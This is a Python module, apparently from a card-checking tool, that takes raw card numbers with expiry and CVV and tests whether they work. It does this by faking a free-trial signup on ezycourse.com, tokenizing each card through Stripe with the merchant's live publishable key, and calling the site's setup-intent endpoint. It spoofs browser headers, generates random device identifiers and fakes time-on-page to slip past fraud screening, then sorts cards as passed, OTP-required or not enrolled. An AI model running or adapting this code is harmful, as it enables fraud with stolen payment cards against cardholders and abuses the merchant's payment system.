from __future__ import annotations
import json, random, time
from typing import Any, Dict
import requests

from .braintree import lookup_bin, detect_brand, fraud_score

STRIPE_PK = "pk_live_51NMHTlLvIw0k1EPu80ivQ0HYQ9NUotEncPEpUYYytP8YkUPB4vNGYICv1rB5Emf6nD1UzKXd0wKzdXnumGJqYPDt00Huwrpsfq"


def check_card_stripe(card_input: str, hcaptcha_token: str, xsrf_token: str) -> Dict[str, Any]:
    parts = card_input.strip().replace("/", "|").split("|")
    if len(parts) < 4:
        return {
            "status": "ERROR", "message": "INVALID_FORMAT", "brand": "UNKNOWN",
            "last4": "0000", "bin_info": None, "time": 0, "enrolled": "UNKNOWN",
            "score": 0, "rating": "-", "reasons": "",
        }
    cc, mm, yy, cvv = parts[0], parts[1].zfill(2), parts[2], parts[3]
    t0 = time.time()
    bin_info = lookup_bin(cc[:6])
    brand = detect_brand(cc)

    try:
        sess = requests.Session()
        headers1 = {
            "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "accept-language": "en-US,en;q=0.9",
            "referer": "https://ezycourse.com/",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36",
        }
        params = {
            "plan": "pro", "interval": "month", "trial": "true",
            "utm_source": "header", "utm_medium": "nav_cta",
            "utm_campaign": "free_trial", "utm_content": "mobile_try_free_14d",
        }
        sess.get("https://ezycourse.com/signup", params=params, headers=headers1, timeout=20)

        headers2 = {
            "accept": "application/json",
            "accept-language": "en-US,en;q=0.9",
            "content-type": "application/x-www-form-urlencoded",
            "origin": "https://js.stripe.com",
            "referer": "https://js.stripe.com/",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36",
        }
        params2 = {
            "bin_prefix": cc[:6],
            "key": STRIPE_PK,
            "_stripe_version": "2025-03-31.basil",
        }
        sess.get("https://api.stripe.com/edge-internal/card-metadata", params=params2, headers=headers2, timeout=20)

        guid = "".join(random.choices("0123456789abcdef", k=32))
        muid = "".join(random.choices("0123456789abcdef", k=32))
        sid = "".join(random.choices("0123456789abcdef", k=32))
        data = {
            "type": "card",
            "card[number]": cc,
            "card[cvc]": cvv,
            "card[exp_month]": mm,
            "card[exp_year]": yy,
            "guid": guid, "muid": muid, "sid": sid,
            "payment_user_agent": "stripe.js/142f43c30d; stripe-js-v3/142f43c30d; card-element",
            "referrer": "https://ezycourse.com",
            "time_on_page": str(random.randint(30000, 180000)),
            "client_attribution_metadata[client_session_id]": "".join(random.choices("0123456789abcdef-", k=36)),
            "client_attribution_metadata[merchant_integration_source]": "elements",
            "client_attribution_metadata[merchant_integration_subtype]": "card-element",
            "client_attribution_metadata[merchant_integration_version]": "2017",
            "client_attribution_metadata[wallet_config_id]": "".join(random.choices("0123456789abcdef-", k=36)),
            "key": STRIPE_PK,
            "_stripe_version": "2025-03-31.basil",
            "radar_options[hcaptcha_token]": hcaptcha_token,
        }
        r3 = sess.post("https://api.stripe.com/v1/payment_methods", headers=headers2, data=data, timeout=60)
        pm = r3.json()
        pm_id = pm.get("id")
        if not pm_id:
            err = pm.get("error", {})
            msg = err.get("message", err.get("code", "TOKENIZE_FAILED"))
            sc, rt, rs = fraud_score({}, "tokenize_failed", "UNKNOWN", brand, bin_info or "")
            return {
                "status": "FAILED", "message": str(msg)[:120], "brand": brand,
                "last4": cc[-4:], "bin_info": bin_info, "time": time.time() - t0,
                "enrolled": "UNKNOWN", "score": sc, "rating": rt, "reasons": rs,
            }

        headers4 = {
            "accept": "application/json, text/plain, */*",
            "accept-language": "en-US,en;q=0.9",
            "content-type": "application/json",
            "origin": "https://ezycourse.com",
            "referer": "https://ezycourse.com/signup?plan=pro&interval=month&trial=true",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36",
            "x-xsrf-token": xsrf_token,
        }
        r4 = sess.post(
            "https://ezycourse.com/api/ezycourse/onboarding/create-setup-intent",
            headers=headers4,
            json={"stripe_payment_method_uuid": pm_id, "is_trial": True},
            timeout=45,
        )
        resp_json = {}
        try:
            resp_json = r4.json()
        except Exception:
            pass

        txt = json.dumps(resp_json).lower()
        if r4.status_code == 200 and ("success" in txt or "setup_intent" in txt or "client_secret" in txt or "ok" in txt):
            st = "PASSED"
            msg = "success"
        elif "requires_action" in txt or "authentication" in txt:
            st = "OTP_REQUIRED"
            msg = "requires_action"
        elif r4.status_code == 400 or "error" in txt or "declined" in txt:
            st = "NOT_ENROLLED"
            msg = resp_json.get("message", resp_json.get("error", "declined"))
            if isinstance(msg, dict):
                msg = msg.get("message", "declined")
        else:
            st = "FAILED"
            msg = f"http_{r4.status_code}"

        enr = "ENROLLED" if st == "PASSED" else ("NOT_ENROLLED" if st == "NOT_ENROLLED" else "UNKNOWN")
        sc, rt, rs = fraud_score({}, "authenticate_successful" if st == "PASSED" else "authenticate_rejected", enr, brand, bin_info or "")
        return {
            "status": st, "message": str(msg)[:120], "brand": brand,
            "last4": cc[-4:], "bin_info": bin_info, "time": time.time() - t0,
            "enrolled": enr, "score": sc, "rating": rt, "reasons": rs,
        }
    except Exception as e:
        sc, rt, rs = fraud_score({}, "tokenize_failed", "UNKNOWN", brand, bin_info or "")
        return {
            "status": "ERROR", "message": type(e).__name__, "brand": brand,
            "last4": cc[-4:], "bin_info": bin_info, "time": time.time() - t0,
            "enrolled": "UNKNOWN", "score": sc, "rating": rt, "reasons": rs,
        }
